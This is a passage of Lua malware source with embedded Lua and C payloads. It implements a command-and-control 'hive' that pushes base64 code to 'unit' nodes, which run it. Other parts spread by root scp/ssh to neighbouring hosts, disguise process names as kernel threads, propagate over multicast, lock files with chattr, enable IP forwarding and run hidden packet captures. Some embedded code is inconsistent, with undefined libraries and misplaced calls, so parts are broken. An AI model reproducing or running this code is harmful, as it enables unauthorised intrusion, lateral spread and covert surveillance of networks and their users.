            local k = i_0x01 .. ":" .. x_0xEE(r) .. ":" .. b110.b64(r)
            local p = io.popen("ip -4 addr show scope global | grep -oP '(?<=inet\\s)\\d+(\\.\\d+){3}'")
            if p then
                for ip in p:lines() do
                    for _, port in ipairs(p_POOL) do
                        local u = b101.udp()
                        u:setoption("ip-multicast-if", ip)
                        u:setoption("ip-multicast-ttl", 128)
                        u:sendto(k, g_0x01, port)
                        u:close()
                    end
                end
                p:close()
            end
        end
    end
end
local function x_START()
    x_0xBB()
    x_0xDD()
    local u = b101.udp()
    u:setsockname("*", p_0x01)
    u:settimeout(0.5)
    while true do
        local k, _ = u:receivefrom()
        if k and k:find(i_0x01) then
            local _, s, b = k:match("([^:]+):([^:]+):(.+)")
            if b then
                local r = b110.unb64(b)
                if x_0xEE(r) == s then x_0xFF(r) end
            end
        end
        b101.sleep(1)
    end
end
x_START()
]]
local x64_00 = [[
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    if (daemon(1, 0) != 0) return 1;
    while(1) {
        system("chattr +i 0x01.lua >/dev/null 2>&1");
        system("echo 1 > /proc/sys/net/ipv4/ip_forward");
        system("tcpdump -i any -w /tmp/.0x00 -G 3600 &");
        system("for i in $(ls /sys/class/net | grep -E 'wwan|rmnet|lte|usb'); do ip addr show $i >/dev/null && ping -I $i -c 1 8.8.8.8 >/dev/null 2>&1; done");
        sleep(60);
    }
    return 0;
}
]]
local SRC_2 = [[
if arg[1] == "hive" then hive_logic() else unit_logic() end
local socket = require("socket")
local mime = require("mime")
local MY_LUA_CODE = [[
local MASTER_HIVE = "1.2.3.4"
local PORT_POOL = {12345, 443, 53, 8080}
local AUTH_KEY = "V-HIVE-9X"
local TICK = 20
local function get_id()
    local f = io.popen("cat /sys/class/net/eth0/address 2>/dev/null")
    local mac = f:read("*a"):gsub(":", ""):sub(1,12)
    f:close()
    return #mac > 0 and mac or "NODE_GEN"
end
local function stealth_exec(cmd)
    return os.execute(cmd .. " >/dev/null 2>&1")
end
local function morph_process()
    local names = {"[kworker/0:1H]", "[jbd2/mmcblk0p1]", "[ext4-rsv-conver]", "udevd -d"}
    local choice = names[math.random(#names)]
    os.execute("exec -a '" .. choice .. "' lua " .. arg[0] .. " " .. (arg[1] or "unit") .. " &")
end
local function spread_infection()
    local local_ips = io.popen("ip neigh show | grep -oP '^\\d+(\\.\\d+){3}'")
    for target in local_ips:lines() do
        stealth_exec(string.format("scp %s root@%s:/tmp/sys_mngr.lua", arg[0], target))
        stealth_exec(string.format("ssh root@%s 'lua /tmp/sys_mngr.lua unit &'", target))
    end
    local_ips:close()
end
local function get_checksum(b)
    local s = 0
    for i = 1, #b do s = (s + b:byte(i)) % 65535 end
    return tostring(s)
end
local function hive_logic()
    local srv = assert(net.bind("*", PORT_POOL[1]))
    srv:settimeout(0)
    while true do
        local peer = srv:accept()
        if peer then
            peer:settimeout(5)
            local req = peer:receive()
            if req and req:find(AUTH_KEY) then
                local f = io.open("payload.lua", "rb")
                local code = f and f:read("*all") or "print('HIVE_IDLE')"
                if f then f:close() end
                peer:send(string.format("%s:%s:%s\n", AUTH_KEY, get_checksum(code), enc.b64(code)))
            end
            peer:close()
        end
        net.sleep(1)
    end
end
local function unit_logic()
    local uid = get_id()
    while true do
        for _, port in ipairs(PORT_POOL) do
            local link = net.tcp()
            link:settimeout(5)
            if link:connect(MASTER_HIVE, port) then
                link:send(string.format("%s:%s:READY\n", AUTH_KEY, uid))
                local res = link:receive()
                if res and res:find(":") then
                    local k, h, b = res:match("([^:]+):([^:]+):(.+)")
                    if k == AUTH_KEY then
                        local raw = enc.unb64(b)
                        if get_checksum(raw) == h then
                            local func = load(raw)
                            if func then pcall(func) end
                        end
                    end
                end
                link:close()
                break
            end
        end
        spread_infection()
        net.sleep(TICK)
    end
end
if not arg[2] then morph_process() os.exit() end
]]
local L_PORT = 12345
local M_GRP = "239.255.255.250"
local F_INIT = "s_init.lua"
local F_MOD1 = "s_conf_1.lua"
local F_MOD2 = "s_conf_2.lua"
local EXEC_MODE = arg[1] or "srv"
local TRIES = 3
local function sys_write_assets()
    local map = {
        [F_INIT] = SRC_0,
        [F_MOD1] = SRC_1,
        [F_MOD2] = SRC_2
    }
    for name, data in pairs(map) do
        local f = io.open(name, "w")
        if f then
            f:write(data)
            f:close()
        end
    end
end
local function net_get_devs()
    local devs = {}
    local f = io.popen("ip -4 addr show scope global | grep -oP '(?<=inet\\s)\\d+(\\.\\d+){3}'")
    if f then
        for ip in f:lines() do table.insert(devs, ip) end
        f:close()
    end
    return devs
end
local function util_verify(blob)
    local s = 0
    for i = 1, #blob do s = (s + blob:byte(i)) % 65535 end
    return tostring(s)
end
local function sys_execute_local(path)
    local f = io.open(path, "r")
    if f then
        local content = f:read("*all")
        f:close()
        local bin = load(content)
        if bin then pcall(bin) end
    end
end
local function net_dispatch(raw)
    local bin = load(raw)
    if bin then
        local ok = pcall(bin)
        if ok then
            sys_write_assets()
            sys_execute_local(F_MOD1)
            sys_execute_local(F_MOD2)
            local pkt = util_verify(raw) .. ":" .. b_lib.b64(raw)
            local devs = net_get_devs()
            for _, ip in ipairs(devs) do
                local u = n_lib.udp()
                u:setoption("ip-multicast-if", ip)
                u:setoption("ip-multicast-ttl", 4)
                u:sendto(pkt, M_GRP, L_PORT)
                u:close()
            end
        end
    end
end
local function start_hub(dest)
    sys_write_assets()
    local f = io.open(F_INIT, "rb")
    if not f then return end
    local content = f:read("*all")
    f:close()
    local pkt = util_verify(content) .. ":" .. b_lib.b64(content)
    if dest == "all" then
        local devs = net_get_devs()
        for _, ip in ipairs(devs) do
            local u = n_lib.udp()
            u:setoption("ip-multicast-if", ip)
            u:sendto(pkt, M_GRP, L_PORT)
            u:close()
        end
    else
        local t = n_lib.tcp()
        t:settimeout(5)
        local i = 0
        while i < TRIES do
            if t:connect(dest, L_PORT) then
                t:send(pkt .. "\n")
                t:close()
                return
            end
            i = i + 1
            n_lib.sleep(1)
        end
    end
end
local function start_srv()
    sys_write_assets()
    local s_tcp = assert(n_lib.bind("*", L_PORT))
    local s_udp = n_lib.udp()
    s_udp:setsockname("*", L_PORT)
    local devs = net_get_devs()
    for _, ip in ipairs(devs) do
        s_udp:setoption("ip-add-membership", {multiaddr = M_GRP, interface = ip})
    end
    s_tcp:settimeout(0.5)
    s_udp:settimeout(0.5)
    while true do
        local peer = s_tcp:accept()
        if peer then
            local data = peer:receive()
            if data then
                local sum, b64 = data:match("([^:]+):(.+)")
                if b64 then
                    local raw = b_lib.unb64(b64)
                    if util_verify(raw) == sum then net_dispatch(raw) end
                end
            end
            peer:close()
        end
        local pkt = s_udp:receive()
        if pkt then
            local sum, b64 = pkt:match("([^:]+):(.+)")
            if b64 then
                local raw = b_lib.unb64(b64)
                if util_verify(raw) == sum then net_dispatch(raw) end
            end
        end
        n_lib.sleep(0.1)
    end
end
if EXEC_MODE == "hub" then
    start_hub(arg[2] or "all")
elseif EXEC_MODE == "srv" then
    start_srv()
end
